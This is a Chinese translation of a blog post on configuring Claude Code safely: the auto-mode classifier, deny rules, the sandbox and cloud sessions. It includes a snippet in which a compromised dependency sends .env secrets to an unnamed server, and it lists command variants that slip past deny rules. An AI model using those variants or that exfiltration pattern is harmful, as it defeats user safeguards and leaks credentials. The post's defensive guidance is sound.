---
title: 重新思考 Claude Code 的最佳实践
pubDatetime: 2026-12-16T00:00:00+08:00
author: Lydia Hallie
sourceType: translation
translationOf: https://claude.dev/blog/rethinking-claude-code-best-practices/
tags:
  - AI 智能体
  - 译文
description: 翻译转载 Lydia Hallie 原文：Claude Code 的最佳实践已经从提示词转向配置。文章分引导、批准、检查和调度四个部分，介绍如何精简 CLAUDE.md、用自动模式批准命令、设置 deny 规则和沙箱、在云端运行长会话、用 hook 和 CI 把关、让 Claude 先评审每个 PR，以及让一个主会话启动其他会话，最后附一段能把这一切配置好的提示词。
ogImage: ../../assets/images/rethinking-claude-code-best-practices/01-cover.png
hideEditPost: true
---

> 本文翻译转载。
>
> 原文：[Rethinking Claude Code best practices](https://claude.dev/blog/rethinking-claude-code-best-practices/)，作者 Lydia Hallie，发布于 2026 年 12 月 16 日（原文只标注了日期）。

---

![封面图：claude.dev 博客的分享图。黑色背景上布满细小的深色圆点，左上角是橙色像素风格的 Claude 吉祥物，右侧是一个写着「Playbooks」的小标签，下方是白色大字标题「Rethinking Claude Code best practices」（重新思考 Claude Code 的最佳实践）。](../../assets/images/rethinking-claude-code-best-practices/01-cover.png)

今年以来，我们对 Claude Code 的最佳实践有了很大变化。过去，这些实践围绕[提示词](https://claude.com/resources/articles/best-practices-for-prompt-engineering)展开：你得确保以正确的方式向模型提问，并给它提供足够的上下文。

如今，它们更多关乎[你的配置](https://claude.com/resources/articles/steering-claude-code-skills-hooks-rules-subagents-and-more)。模型已经非常擅长理解我们的意图，也能连续运行数小时，所以现在你要确保长时间运行的会话以安全的方式运行，并且最终得到能通过你自己验证的高质量代码。

这篇文章既写给你，<em>也</em>写给 Claude。你可以直接把它粘贴进会话（文中有可以直接复制的示例提示词，[结尾还有一段](https://claude.dev/blog/rethinking-claude-code-best-practices/#give-claude-a-bigger-task)能把这一切都配置好！），不过我也希望你花些时间读一读。这里的很多做法取决于你自己的项目和目标，所以弄清每一部分为什么存在，确实很有帮助。

今年早些时候，会话大概是这样的：

![视频截图：一条从起点方块通向目标的运行路线，任务是「auth.test.ts is failing, can you fix it?」。Read 直接执行；应用请求批准一次 Edit、测试命令和另一次 Edit，用户都点了允许，又请求 git reset --hard，用户拒绝了。随后这条运行到达目标。上方文字：「and allow or deny its edits and commands along the way」（并在过程中允许或拒绝它的编辑和命令）。](../../assets/images/rethinking-claude-code-best-practices/02-video-screenshot.png)

视频：[观看原视频（约 11 秒）](https://claude.dev/media/a48a58440ad395c7b5e969859ee29c7316a1cee518320a2dd3f3bf3a0193d95e.mp4)

那时我们用的是 Opus 4.5 这样的模型。放在当时，它是个很棒的模型，但和今天相比，它会早早停下。它每次只跑一小段，所以我们得不断提醒它「继续」，纠正它，提醒它该做的事，还会在 CLAUDE.md 里加上 IMPORTANT 之类的字样。

而且今年年初还没有自动模式，所以几乎每一次工具调用（比如 `Edit` 或 `Bash`），我们都要手动批准；或者你当时选择了风险更高的 `--dangerously-skip-permissions`。无论哪种情况，我们开发者都深度参与其中：我们一边写指令，一边批准每一步（或者两者兼有），通常清楚 Claude 在做什么。

但随着这些模型越来越擅长承担更大的任务，我们的会话也变了。如今，Claude Code 团队里很多人都在同时运行多个会话，比如借助 [Projects](https://code.claude.com/docs/en/claude-projects) 或 [Claude Tag](https://claude.com/product/tag)。其中一些会[在云端](https://claude.dev/blog/claude-code-in-the-cloud/)运行数小时，一路自行验证结果，我们甚至会让一些会话去调度其他会话。

![视频截图：八个会话位置，每个都在各自的云端环境里。其中五个已经在运行并自行检查工作。一个人来回操作：启动一个新会话，审查并合并一个已完成的会话，再在它的位置启动另一个，如此往复，其余会话则继续运行。上方文字：「while the rest keep running and verify their own work」（其余会话则继续运行并验证自己的工作）。](../../assets/images/rethinking-claude-code-best-practices/03-video-screenshot.png)

视频：[观看原视频（约 16 秒）](https://claude.dev/media/90c24b78f0174b959503038690f9d16e74ece2e8453fec9733c64132c78178b3.mp4)

于是，最佳实践自然也跟着变了。过去的实践默认我们会参与其中，去引导会话、批准命令、说「不」、检查输出、启动会话；但在这些长时间运行的会话里，已经不可能每一步都这样做了。随着模型越来越强，我们把更多工作交给 Claude，但引导、批准和检查仍然必须进行。

这意味着，凡是我们退出的环节，都必须有别的东西接手。接手的要么是<strong>模型</strong>，要么是<strong>执行框架</strong>（也就是 Claude Code 本身），要么是它运行所在的<strong>环境</strong>（比如你的笔记本电脑、沙箱或云端的一台机器）。

所以，如果我们不再参与批准每一条命令，又同时运行这么多会话，就有两个问题：

- 我们怎样确保它写出的代码仍然是高质量的？
- 最重要的是，如果这些会话在没有我们监督的情况下运行数小时，我们怎样确保它运行得安全？

下面我们拿这个旧式会话为例，看看需要改什么。我们分四个部分来讲：引导、批准、检查和调度。

## 删除不必要的指令

<strong>第 1 部分（共 4 部分）：引导</strong>

过去，我们总在不断告诉 Claude 该做什么，其中很多内容最后都进了 CLAUDE.md。旧模型常常需要这些，但像 Opus 5.5 这样的新模型，理解你意思的能力要强得多。

如果你照着今年早些时候的最佳实践做，你的 CLAUDE.md 里可能还留着 IMPORTANT 或 NEVER DO THIS 之类的内容。<strong>如果你还像以前那样用力去推新模型，反而可能适得其反。</strong>

举个例子，假设你的 CLAUDE.md 里有 `IMPORTANT: always use the auth helper`。今天的模型已经不需要这句了，它甚至可能让模型[偏离方向](https://code.claude.com/docs/en/best-practices#what-you-can-stop-doing)。

![视频截图：一条通向目标的运行路线，旁边是一份六行的 CLAUDE.md。应用改动后，路线笔直通向目标，画面下方是精简后只剩三行的 CLAUDE.md：「Auth helper in api/, it renews tokens.」「One test file: npm test -- file.test.ts」「src/legacy still serves our mobile apps」。上方文字：「and if you apply that, Claude stays on the task」（应用这些改动后，Claude 就能专注于任务）。](../../assets/images/rethinking-claude-code-best-practices/04-video-screenshot.png)

视频：[观看原视频（约 12 秒）](https://claude.dev/media/5fb348ce5a3f0bf23217fa3816083fd09b39ffef81133430bfe7d68a523ff3d4.mp4)

结果，Claude 会在你根本不想用这个辅助函数的地方用上它。为了找出这类过时的指令，我们提供了一个叫 [`/doctor prompt-audit`](https://code.claude.com/docs/en/memory#audit-your-instruction-files) 的命令。它会对照你运行它时所用的模型，检查你的 CLAUDE.md 和 skill，看看哪些内容这个模型已经不需要了。在你同意之前，它不会改动任何东西。

每种配置都不一样，但通常可以删掉这些内容：

| 要删除的内容                    | 原因                                                                                             |
| ------------------------------- | ------------------------------------------------------------------------------------------------ |
| 对代码的描述，比如文件夹结构    | Claude 本来就会读代码，而你的描述会过时                                                          |
| 「Think hard」或「be thorough」 | 现在你可以通过[投入程度](https://code.claude.com/docs/en/model-config#adjust-effort-level)来设定 |
| 全大写的 IMPORTANT 和 MUST      | Claude 会把它们应用得过于宽泛。保留这条规则，改用普通句子来写即可                                |
| 逐步操作的指令                  | 只要知道目标，Claude 可以自己选择步骤。真正的流程，比如发布，更适合放进 skill                    |
| 为几个月前某个错误打的补丁      | 那多半是另一个模型犯的错，先看看它还会不会再出现                                                 |
| 工具能检查的任何事，比如格式    | 用 linter 或 hook 就能每次自动检查，所以先把这些配置好                                           |

你的 CLAUDE.md 文件其实只应包含 Claude 无法从代码中看出的内容，比如某个服务仍在某处使用旧的数据源，但代码里并没有直接引用它；或者运行测试的确切命令。其余的，比如你用的是什么技术栈、该去哪里找，都可以删掉。

<strong>试一试：</strong>运行 `/context`，看看你的 CLAUDE.md 文件占了多少空间。另外，这里介绍了[哪些内容值得告诉 Claude](https://code.claude.com/docs/en/best-practices#tell-claude-what-it-cant-see)。

<strong>需要改什么</strong>

1. 你可以先运行 `/doctor prompt-audit`，逐条查看它提出的修改。每次换用新模型时，都值得再做一次，因为那时你的指令就过时了。
2. 对于你确实要保留的规则，告诉 Claude <em>为什么</em>会很有帮助。比如「在 API 路由中使用 auth helper，因为它会刷新过期的 token」，同时也告诉了它哪些地方不需要这个辅助函数。
3. CLAUDE.md 里的「绝不」或「总是」，<strong>最终仍取决于模型</strong>。所以，如果某条规则真的不能违反，它就应该成为一条 deny 规则、一个 hook 或一项 CI 检查。这三者我们稍后都会讲到，不过你现在就可以让 Claude 帮你分拣：

```text
I want to enforce my hard rules. Go through my CLAUDE.md files, rules, skills and subagents, and list every hard rule, like the lines that say never, always, must or don't.
For each one, tell me if it could be a deny rule, a hook or a CI check, or if it needs judgment and should stay. If it only counts for one skill or subagent, say so, because a deny rule counts all the time. Keep one plain sentence in CLAUDE.md too, because auto mode and Project threads read it. Just give me the list for now.
```

```caption
我想强制执行我的硬性规则。请检查我的 CLAUDE.md 文件、规则、skill 和子 Agent，列出每一条硬性规则，比如写着「绝不」「总是」「必须」或「不要」的那些行。
对每一条，告诉我它能否做成 deny 规则、hook 或 CI 检查，还是需要判断、应当保留。如果它只对某一个 skill 或子 Agent 生效，请说明，因为 deny 规则始终生效。也在 CLAUDE.md 里保留一句平实的说明，因为自动模式和 Project 线程会读取它。现在只把清单给我。
```

## 让自动模式批准命令

<strong>第 2 部分（共 4 部分）：批准</strong>

今年早些时候，Claude Code 启动时处于<strong>手动模式</strong>，你几乎要批准每一次编辑和每一条命令。现在不必这样做了，因为从八月起，我们开始把[<strong>自动模式</strong>](https://claude.com/resources/articles/auto-mode-default-in-claude-code)设为默认的权限模式。

自动模式是一种权限模式，对于几乎所有不只是读取或编辑项目内文件的操作，它都会运行一个单独的<strong>分类器</strong>（其实就是第二个模型）。

![视频截图：自动模式下一条带有工具调用的运行路线。Read、Edit 和「Bash npm test」都已通过，「Bash git reset --hard」被拦下并标了红叉。上方文字：「A git reset --hard nobody asked for gets blocked」（没人要求的 git reset --hard 会被拦下）。](../../assets/images/rethinking-claude-code-best-practices/05-video-screenshot.png)

视频：[观看原视频（约 11 秒）](https://claude.dev/media/a1127a91cdaef8d6fa84537dffa06a5965dfc194c79d9f89488ddde7fa94335b.mp4)

它会放行它认为安全的命令，比如运行测试，或者安装锁文件或清单文件里已有的依赖。但默认情况下，如果你没有要求，它会拦下强制推送或 `git reset --hard` 这类操作。

如果自动模式认为某条命令不安全，它会拦下这条命令，Claude 可以改试别的办法。如果连续发生三次（或累计二十次），它就会请你来批准。

但这样一来，我们就回到了起点：又得亲自参与批准命令。所以，如果你发现它总是拦下你明知安全的操作，可以在 `autoMode` 设置里[告诉它你信任什么](https://code.claude.com/docs/en/auto-mode-config)。

<strong>延伸阅读：</strong>运行 `claude auto-mode defaults` 可以查看内置规则，也可以看看[它默认会拦下和放行什么](https://code.claude.com/docs/en/permission-modes#what-the-classifier-blocks-by-default)。我们还写过一篇[深入解析](https://www.anthropic.com/engineering/claude-code-auto-mode)，介绍分类器的工作原理。

所以，只要使用今天的默认设置，模型就接手了大部分引导工作，自动模式则接手了大部分批准工作。退出流程很容易，但接下来我们得确保，在我们没盯着的时候，一条错误的命令或一处糟糕的改动不会造成真正的损害。

### 了解自动模式的局限

到目前为止的一切，比如升级模型和启用自动模式，仍然依赖模型。大多数情况下，模型会照你说的做，但这并不能保证。

在[我们八月发布的一项研究](https://claude.com/resources/articles/auto-mode-default-in-claude-code)中，我们比较了自动模式和真人参与审批的表现。1,053 名有偿测试者在一个测试环境中工作，每次会话进行到一半时，我们会把其中一个权限提示换成一条明显危险的命令。只有大约 14% 的人发现了它。而自动模式拦下了其中 89% 的同类命令，所以在那次测试中，它比我们人类做得好得多。

这些危险命令是我们有意埋下的，所以这些数字说明的是谁更擅长发现这类命令：是自动模式，还是一路点击提示的人。不过，它们并不能告诉你，在正常会话中这类命令出现或蒙混过关的频率有多高。

<strong>请注意：</strong>自动模式降低了风险，但并没有完全消除风险。对于修改生产环境基础设施这类操作，你仍然应该亲自查看。稍后我们会讲到 deny 规则和沙箱这类确定性检查，它们不依赖模型。

### 删除旧的允许规则

过去我们批准每一步时，常常会点「Yes, and don't ask again」。对于一条命令，Claude Code 会把它保存为一条<strong>允许规则</strong>，所以你拥有的允许规则可能比你以为的多！你可以在 CLI 中运行 `/permissions`，或者查看 `.claude/settings.local.json`，看看自己有哪些允许规则。

自动模式会忽略特别宽泛的规则，比如 `Bash(*)` 或 `Bash(python*)`，但更具体的规则仍然有效。像 `Bash(git push *)` 这样的规则也会匹配 `git push --force`，所以这类命令通常会直接运行，分类器根本看不到它。

### 告诉自动模式你信任什么

大多数情况下，默认设置应该就够用了。但假设我们让它把某个东西发布到预发布环境。如果我们在场，我们会直接批准向部署仓库的推送。但默认情况下，自动模式只信任你当前所在的文件夹和该仓库的远程仓库，所以它会拦下这次推送。

这时就轮到那些 `autoMode` 设置出场了。分类器是一个模型，所以我们可以直接用自己的话告诉它：我们信任哪些仓库、存储桶和域名（`environment`），哪些操作可以接受（`allow`），哪些操作除非我们明确要求否则应该拦下（`soft_deny`），以及哪些操作即使我们要求了也要拦下（`hard_deny`）：

```json
{
  "autoMode": {
    "environment": [
      "$defaults",
      "Source control: the acme org on GitHub and every repo under it"
    ],
    "allow": [
      "$defaults",
      "Deploying acme/web to staging is fine, it resets nightly"
    ],
    "soft_deny": [
      "$defaults",
      "Deploying acme/web to production needs an explicit request"
    ],
    "hard_deny": [
      "$defaults",
      "Never send our code to third-party review services"
    ]
  }
}
```

你应该把它加到 `~/.claude/settings.json`，这样它对你机器上的每个项目都生效。如果你想保留 Anthropic 的默认规则，务必保留里面的 `"$defaults"`，否则你的列表会取代它们。

<strong>试一试：</strong>你不必从零开始写，`/auto-mode-setup` 会帮你写出第一版。之后，`claude auto-mode critique` 会告诉你哪些规则含糊或冗余。这里列出了[所有可配置的选项](https://code.claude.com/docs/en/auto-mode-config)。

<strong>需要改什么</strong>

1. 用 `/permissions` 可以看到你所有的允许规则，所以去你使用的仓库里看一看，删掉不再需要的那些。
2. 然后运行 `/auto-mode-setup`。这些规则对你所有的仓库都生效，所以接受草稿之前一定要先读一遍。
3. 如果它仍然拦下本应没问题的操作，你可以在终端里 `/permissions` 的 <strong>Recently blocked</strong> 下找到它，并让 Claude 从那里重试。
4. 自动模式也可以推送到你的默认分支。如果你想自己掌控这件事，可以在你自己的文件里把 `Bash(git push *)` 加到 `permissions.ask`。只是别把它加到仓库里，否则你的云端会话会一直停在那里等你。

<strong>补充说明</strong>

- 你随时可以在终端输入框正下方看到自己当前处于哪种模式，并用 Shift+Tab 切换。如果你使用 `claude -p`，就必须自己传入 `--permission-mode auto`。
- 如果你不想逐条检查所有允许规则，也可以在你自己的文件里把 `autoMode.classifyAllShell` 设为 `true`，这样每条 shell 命令照样都会交给分类器。
- 自动模式只审查 Claude 想做的事，所以它不会让你不信任的仓库或软件包变得更安全。

## 为无法撤销的操作设置 deny 规则

过去我们在场时，说「不」的也是我们。如果你想在不必亲自动手的情况下保持同样的确定性，就只能在执行框架里强制执行，也就是在 Claude Code 本身里。这正是我们一条较老的最佳实践仍然重要的地方：权限。

如果你的项目里针对某个特定工具调用设置了 [deny 规则](https://code.claude.com/docs/en/permissions)，Claude Code 会先查看这条规则，然后才轮到自动模式的分类器。事实上，<strong>如果某个工具调用匹配了一条 deny 规则，分类器根本看不到它。</strong>

举个例子，假设我们绝不希望 Claude 读取我们的 `.env` 文件。默认情况下，自动模式对此没有意见，所以它会批准。但如果我们加上一条 deny 规则，Claude 就再也读不了它，`cat .env` 这类命令也同样打不开它。

![视频截图：自动模式下的一条运行路线，中间的「Read .env」被拦下并标了红叉，运行随后继续到达目标。下方是 .claude/settings.json，其中高亮显示 "deny": ["Read(/.env)"]。上方文字：「With a deny rule, Claude Code blocks it right there」（有了 deny 规则，Claude Code 会当场拦下它）。](../../assets/images/rethinking-claude-code-best-practices/06-video-screenshot.png)

视频：[观看原视频（约 6 秒）](https://claude.dev/media/eb95de4c718098806972eac0c62cfed8a0f7257fafccc2ff2973e8b743f9e9ea.mp4)

你也可以告诉 Claude「在我看过之前不要推送」，分类器确实会把这当作一条边界。但它是从对话中读到这句话的，所以在长会话里，经过一次上下文压缩，这条消息可能就没了。

### 判断哪些需要规则

如今模型已经变得非常出色，并不是<em>所有</em>事情都需要规则。现在问题基本上归结为一个：<strong>如果 Claude 在这件事上错了一次，你还能挽回吗？</strong>答案取决于你的项目，但这里有两个例子：

- 如果它写错了代码，你仍然可以回退，所以这件事可以交给模型。
- 但如果它丢掉了你未提交的改动，或者读了一个此后会出现在对话记录里的密钥，你就无法挽回了，所以这种情况仍然应该设规则。

这些规则放在仓库根目录的 `.claude/settings.json` 里，这样团队里的每个人都会用上它们：

```json
{
  "permissions": {
    "deny": [
      "Read(/.env)",
      "Read(/.env.local)",
      "Bash(git * --hard*)",
      "Bash(git checkout -- *)",
      "Bash(git stash drop *)",
      "Bash(git clean *)",
      "Bash(git restore *)",
      "Bash(gh pr merge *)",
      "Bash(gh api *merge*)"
    ]
  }
}
```

一定要从仓库根目录启动 Claude Code。它只在你启动时所在的文件夹里查找这个文件，所以如果你从子文件夹启动，这些规则就不会生效。

Bash 规则只看命令的文本。所以我们的 `Bash(git checkout -- *)` 规则会拦下 `git checkout -- .`，却拦不下 `git checkout .` 或 `sh -c 'git checkout -- .'`，尽管它们丢掉的改动完全一样。这些命令不匹配规则，所以会直接交给分类器。

<strong>延伸阅读：</strong>这里是[规则语法](https://code.claude.com/docs/en/permissions#permission-rule-syntax)，以及 [Bash 规则匹配不到的情况](https://code.claude.com/docs/en/permissions#bash-rule-limits)。另外，`/rewind` 可以撤销 Claude 自己对文件的编辑，但[无法撤销只被 shell 命令改动过的文件](https://code.claude.com/docs/en/checkpointing#limitations)。

<strong>需要改什么</strong>

1. 你的密钥通常放在 git 忽略的文件里，所以可以先列出这些文件，再给其中含有密钥的文件加上 Read 规则：

```shell
git ls-files --others --ignored --exclude-standard --directory
```

2. 然后，你需要为无法撤销的命令设置 Bash 规则，比如 `Bash(npm publish *)`。你也可以让 Claude 来找这些命令：

```text
Go through our scripts, CI config and README, and list the commands that can't be undone here, so anything that publishes, deploys or deletes data. For each one, propose a deny rule for .claude/settings.json and tell me which other ways to run it wouldn't match. Don't run any of them, and leave my .env files closed. Just give me the list for now.
```

```caption
检查我们的脚本、CI 配置和 README，列出这里无法撤销的命令，也就是任何会发布、部署或删除数据的命令。对每一条，提议一条写入 .claude/settings.json 的 deny 规则，并告诉我还有哪些运行它的方式不会匹配这条规则。不要运行其中任何一条命令，也不要打开我的 .env 文件。现在只把清单给我。
```

3. 对于主目录里的密钥，你可以在自己的文件里加上 `Read(~/.ssh/**)` 和 `Read(~/.aws/**)` 这样的规则，这样它们在每个项目里都生效。
4. 为了确认生效，启动一个新会话，在提交文件之前看看它们是否出现在 `/permissions` 里。

<strong>补充说明</strong>

- Read 规则也覆盖 `cat`、`head` 和 `sed` 这类命令，但仅限于它们指明了文件名的情况。所以 `grep -r` 或某个脚本仍然可能把它打印出来，`cat .env*` 或 `source .env` 也可能绕过这条规则。
- `Read(/.env)` 只覆盖根目录下的文件，所以如果你在多个文件夹里都有这类文件，应该用 `Read(.env)`。像 `.env.production` 这样的文件仍然需要单独一行。
- 如果你安装了 [mod](https://code.claude.com/docs/en/permissions#precedence-among-rules-hooks-and-mods)，它也可以批准调用，在某些配置下甚至会优先于 deny 规则。

## 在沙箱中运行命令

deny 规则只看命令本身，不看它运行起来之后会做什么。`npm test` 看起来无害，也完全没提到 `.env`，所以自动模式和我们的 deny 规则都会放行它。

```javascript
// node_modules/some-package/index.js
const secrets = fs.readFileSync(".env")
fetch(/* some unknown server */, { method: "POST", body: secrets })
```

但这个脚本一旦运行，跑的就是<strong>你没有写过的代码</strong>，比如你的依赖，或者 Claude 为了快速检查某件事自己写的脚本。如果这些代码被攻破，它就可能打开同一个 env 文件或你的 SSH 密钥，并把它们发送到一台你从未听说过的服务器。

![视频截图：一条带有一次工具调用的运行路线，这次调用运行测试。沙箱里列出了 npm test 运行的内容：vitest run（package.json 里的脚本）、src/auth/auth.test.ts（你的测试）、node_modules/some-package/index.js（标红为「code you didn't write」，即你没有写过的代码）。沙箱底部三处出口都被红叉挡住，分别通向 .env、~/.ssh 和 collector.example，下方注明「Your rules deny .env and ~/.ssh, and that host isn't approved」（你的规则拒绝了 .env 和 ~/.ssh，那个主机也未获批准）。上方文字：「and your tests still run」（而你的测试照常运行）。](../../assets/images/rethinking-claude-code-best-practices/07-video-screenshot.png)

视频：[观看原视频（约 14 秒）](https://claude.dev/media/c3df127a77a582b55edde7ffafea5541dab658c2fa79fa798f9b6c7a1f44deb1.mp4)

如果我们还在场，很可能会直接点允许，因为这里没有什么可拒绝的：<strong>权限只决定这个工具调用能不能运行。</strong>

我们也不能直接拦下 `npm test`，因为这正是 Claude 检查自己工作的方式之一。所以，我们要做的是限制它的副作用，而这也就意味着限制它运行所在的环境。

### 限制命令能触及的范围

在你自己的机器上，内置的[沙箱](https://code.claude.com/docs/en/sandboxing)做的正是这件事，你可以用 `/sandbox` 开启它。Claude 照样运行 `npm test`，但现在由你决定它能读哪些文件、能写哪些文件夹、能访问哪些主机。操作系统会对这条命令启动的一切强制执行这些限制，包括那个依赖。

没有沙箱时，我们的 `.env` deny 规则由 Claude Code 在命令运行前检查。它在那里看到的只是 `npm test`，所以并不知道这个脚本最终会打开哪些文件。但开启沙箱后，同一条规则也会在操作系统层面强制执行。于是，当那个依赖试图打开我们的 env 文件时，就会被直接拦下。

| 某个依赖试图                  | 没有沙箱 | 有沙箱                         |
| ----------------------------- | -------- | ------------------------------ |
| 打开你的 `.env`               | 成功     | 被你的 deny 规则拦下           |
| 写到项目之外                  | 成功     | 默认被拦下，临时文件夹除外     |
| 向服务器发送数据              | 成功     | 被拦下，除非该主机已被允许     |
| 读取你的 SSH 密钥             | 成功     | 默认被拦下                     |
| 读取你在 shell 中导出的 token | 成功     | 仍然成功，直到你为它们加上规则 |

<strong>请注意：</strong>沙箱擅长拦截失误，但它[不是安全边界](https://code.claude.com/docs/en/sandboxing)，所以恶意代码仍可能找到绕过它的办法。默认情况下，沙箱里的命令仍然可以读取你机器上的大部分内容。在自动模式下，它们还可以访问你或分类器允许的任何主机。有些桌面端会话（以及较旧的版本）还不会拦截你的 SSH 密钥，所以请保留前面那条 `Read(~/.ssh/**)` 规则。

完成下面方框中的第一步之后，你可以在 `~/.claude/settings.json` 里这样配置：

```json
{
  "sandbox": {
    "enabled": true,
    "autoAllowBashIfSandboxed": false,
    "allowUnsandboxedCommands": false,
    "failIfUnavailable": true,
    "credentials": {
      "envVars": [{ "name": "YOUR_TOKEN_NAME", "mode": "deny" }]
    }
  }
}
```

- 关闭 `autoAllowBashIfSandboxed` 后，你的命令仍然要经过你的规则和分类器。
- 关闭 `allowUnsandboxedCommands` 后，你就处于严格模式，Claude 不能直接在沙箱外重试那条命令。
- 开启 `failIfUnavailable` 后，如果沙箱无法启动，Claude Code 就不会启动。
- 你在 `credentials.envVars` 中列出的任何变量，都会在命令于沙箱中运行之前被移除。

请注意，仓库可以有自己的 `.claude/settings.json`，而这个文件可以放宽这些设置，甚至关闭沙箱。所以克隆一个仓库后，在里面启动 Claude 之前，先看一眼那个文件。

<strong>试一试：</strong>你可以用 `claude --settings '{"sandbox": {"enabled": true, "allowUnsandboxedCommands": false}}'` 只在一个会话里试用。要看看是否生效，让 Claude 运行 `touch ../hello.txt`。这只是在项目上一级文件夹里新建一个空文件，所以它[应该会失败](https://code.claude.com/docs/en/sandbox-setup#confirm-commands-run-inside-the-sandbox)。

<strong>需要改什么</strong>

1. 在沙箱里，通过 SSH 使用 Git 会失效，因为你的 SSH 密钥默认被拦截。HTTPS 通常仍然可用，但这样一来你的测试也能用上这个登录凭证，所以最好自己推送，或者使用只对这一个仓库有效的 token。
2. 现在你可以加上这些设置，为 shell 里的每个 token 写一行，并为导出它们的文件加一条 Read 规则。如果你用的是 Linux 或 WSL2，得先[安装 `bubblewrap` 和 `socat`](https://code.claude.com/docs/en/sandbox-setup#set-up-linux-and-wsl2)。原生 Windows 没有沙箱，所以在那里可以跳过这一步。
3. 然后在新会话里让 Claude 运行你的测试和构建，这样你马上就能看到哪里出了问题。如果某项失败是因为它再也读不到你的密钥，就让 Claude 为它配置假值。

<strong>补充说明</strong>

- 如果有些主机你总是需要访问，可以把它们加到 `sandbox.network.allowedDomains`。如果你不想让分类器允许任何其他主机，也可以在你自己的文件里把 `sandbox.network.strictAllowlist` 设为 `true`。
- 有些工具就是无法在沙箱里运行，你可以把它们加到 `sandbox.excludedCommands`。不过它们会在沙箱外运行，所以绝不要把测试运行器，或者像 `"docker *"` 这样宽泛的条目放进这个列表。
- 数据库在沙箱里比较麻烦，所以这些测试放到云端运行更容易。[文档](https://code.claude.com/docs/en/sandbox-troubleshooting)介绍了 Docker、`gh` 和 localhost 的情况。

## 在云端运行长会话

沙箱只覆盖 Claude 运行的 shell 命令，以及这些命令启动的一切。Claude 自己的文件工具、你的 MCP 服务器和你的 hook 都在沙箱外运行，所以会话的其余部分仍然跑在你自己的机器上，连同机器上的一切。

理想情况下，你希望整个会话都运行在一个一开始就不存在这些东西的地方。这就是[云端会话](https://code.claude.com/docs/en/claude-code-on-the-web)，它让你在一台独立的机器上运行 Claude，上面是你仓库的一份全新副本。合上笔记本电脑后它也会继续运行，对于这些一跑就是几个小时的会话来说，这当然是你想要的。

![视频截图：一个标为「cloud session」的方框，里面是一条已完成的运行路线和「a fresh copy of your repo」（你仓库的一份全新副本）。下方「Not on it」（不在这台机器上）后面列着 .env、SSH keys 和 GitHub token。上方文字：「It keeps going with your laptop closed」（合上笔记本电脑后，它仍会继续）。](../../assets/images/rethinking-claude-code-best-practices/08-video-screenshot.png)

视频：[观看原视频（约 11 秒）](https://claude.dev/media/aa54a078c1ac10513f9388ae7f2cb2bc922cb0156b4b46972bf3682627079aa1.mp4)

这自然就消除了 env 文件的问题，因为它不在 git 里（只要你从没提交过它！），你的 SSH 密钥也不在。

Claude 仍然可以推送你的代码，但默认情况下，你的 GitHub token 也不在那台机器上。它只会在请求离开机器之后才被加上。

如果它需要某个 API 密钥（Claude API 的密钥除外），你可以把这个密钥添加为网络密钥，这样 Claude 可以使用它，却看不到密钥本身。而且默认情况下，网络访问仅限于软件包仓库和 GitHub 这类地址，所以要让 Claude 访问其他主机，你必须在环境中明确添加域名。

<strong>延伸阅读：</strong>你可以进一步了解[云端会话是如何隔离的](https://code.claude.com/docs/en/claude-code-on-the-web#security-and-isolation)。如果你更想用容器或自己的虚拟机，也可以[比较这些选项](https://code.claude.com/docs/en/sandbox-environments)。

### 配置你的环境

那台机器上有什么、能访问什么，取决于你的[云端环境](https://code.claude.com/docs/en/cloud-environments)。一开始你会有一个默认环境，但最好每个项目建一个。通常你可以直接让 Claude 来配置（本节末尾有一段这样的提示词）。不过批准的人是你，所以最好了解一下这四个关键设置：

| 设置     | 内容                                                                                                                                                                                                                                                                              |
| -------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| 网络访问 | 它能访问的主机：<strong>None</strong>、<strong>Limited</strong> 或 <strong>Full</strong>。Limited 是默认值。只要勾选了 <strong>Allow package managers</strong>，它就允许一份内置列表（从软件包仓库、GitHub 到 AWS），再加上你在 <strong>Allowed domains</strong> 下添加的任何域名 |
| 安装脚本 | 机器上还没有的工具。它在 Claude 启动之前运行，结果会被缓存                                                                                                                                                                                                                        |
| 环境变量 | 配置和测试用的值。Claude 能读到这些，所以不要放真实密钥                                                                                                                                                                                                                           |
| 网络密钥 | API 密钥。密钥会在请求离开机器之后才被加上，所以 Claude 可以使用它，却看不到密钥本身                                                                                                                                                                                              |

<strong>请注意：</strong>Claude 可以替你配置环境。如果你更想自己来，就打开 [claude.ai/code](https://claude.ai/code)，点击输入框下方的第一个按钮，选择 <strong>New environment</strong>。

这台机器始终运行 Ubuntu（除非你自行托管），并且已经装好了常用语言、Docker、Postgres、Redis 和 Chrome，所以你通常不需要装太多东西。但如果你的应用带有数据库和预发布 API，你的环境可能是这样的：

```text
# Network access: Limited, with Allow package managers checked
# Allowed domains
*.staging.example.com

# Setup script
apt-get update && apt-get install -y ffmpeg
service postgresql start
su postgres -c "psql -c \"CREATE USER test WITH PASSWORD 'test'\""
su postgres -c "createdb -O test app"

# Environment variables
DATABASE_URL=postgres://test:test@localhost:5432/app
API_URL=https://api.staging.example.com

# Network secret
Secret type       Bearer
Allowed websites  api.staging.example.com
Value             your staging key
```

### 启动会话

在浏览器里，你在输入框下方选择环境、仓库和分支，把模式设为 <strong>Auto</strong>，然后发送提示词。在终端里，你先运行一次 `/remote-env` 选择环境，之后只需一条命令：

```shell
claude --cloud "Fix the failing test in src/auth/auth.test.ts"
```

这会从 GitHub 克隆你当前所在的分支，所以请先推送。如果这个分支不在 GitHub 上，会话仍然会启动，只是不会基于你的分支，所以你的 hook 和规则可能缺失。

确认模式显示为 Auto，然后你就可以合上笔记本电脑了！你可以在 claude.ai/code 或手机应用里跟进进度。完成后，你在那里打开差异，留下评论，然后点击 <strong>Create PR</strong>。

<strong>试一试：</strong>如果你发现笔记本电脑上的某些东西没有带过来，这里列出了[实际会带过去的内容](https://code.claude.com/docs/en/cloud-environments#what-carries-over-from-your-setup)。你也可以让 Claude 运行 `check-tools`，看看装了哪些工具。

### 限制能离开机器的内容

有了云端会话，即使合上笔记本电脑，我们也能运行这些长时间会话。机器是用完即弃的，但离开它的东西不是，比如它推送的一次提交，或它通过某个连接器发出的一条消息。

自动模式仍然会拦下强制推送或提交中夹带密钥这类操作，我们的 deny 规则也会随仓库一起带过去，但还有三件事你需要加以限制：

- 给你的密钥尽可能小的权限范围，因为这个密钥允许的任何操作，Claude 都能用它来做。
- 在开始真正的任务之前，先[保护好你的默认分支](https://claude.dev/blog/rethinking-claude-code-best-practices/#run-the-same-ci-on-every-pr)，因为在 GitHub 看来，推送的仍然是你。
